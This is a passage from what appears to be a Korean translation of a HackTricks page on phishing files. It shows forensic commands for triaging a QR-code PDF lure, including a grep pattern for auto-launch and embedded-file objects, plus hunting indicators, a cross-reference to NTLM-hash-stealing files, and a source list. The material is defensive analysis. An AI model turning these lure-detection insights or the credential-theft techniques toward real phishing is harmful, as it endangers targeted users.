pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

격리된 분석 시스템에서 인증을 시도하지 말고 디코딩된 목적지와 리디렉션을 확인하세요. 유용한 헌팅 지표로는 메일 본문이 거의 비어 있고 QR 코드만 포함된 PDF, 쿼리 매개변수에 삽입된 수신자 이메일 주소, 평판이 좋은 호스팅 서비스를 여러 차례 거치는 리디렉션, 그리고 IP, 지리적 위치, 쿠키, 리퍼러 또는 사용자 에이전트에 따라 달라지는 반환 콘텐츠가 있습니다. 단일 샌드박스 요청에는 미끼만 반환될 수 있으므로, 통제된 프로필을 사용해 요청 결과를 비교하세요.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>NTLM 해시를 탈취하는 Windows 파일

**NTLM 자격 증명을 탈취하는 위치** 페이지를 확인하세요:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [HTB Job – LibreOffice 매크로 → IIS 웹셸 → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – ZipLine 캠페인: 미국 기업을 겨냥한 정교한 피싱 공격](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode: 중국 테마 로더 체인을 통한 Dropping Elephant의 공격 기법 추적](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [TypeLib 하이재킹 – 새로운 COM 지속성 기법(CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – 다양한 정보 탈취 악성코드를 전달하는 PhantomVAI 로더](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – 스테가노그래피(T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – 프로세스 할로잉(T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – 신뢰할 수 있는 개발자 유틸리티를 통한 프록시 실행: MSBuild(T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: 초기 접근 및 회피를 위한 Microsoft Management Console](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Microsoft Security Blog – 위협 행위자들이 세금 신고 시즌을 이용해 세금 관련 피싱 캠페인을 배포](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – UAT-11587 전달 체인 및 Antino 백도어](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER, PapRAT로 무기고 확장](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - ftp 명령](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - 사용자 지정 작업 유형 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - 사용자 지정 작업 반환 처리 옵션](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: 국경의 오크(백서)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research - Gorbag: 우크라이나에서 정보를 수집하는 국경의 오크](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
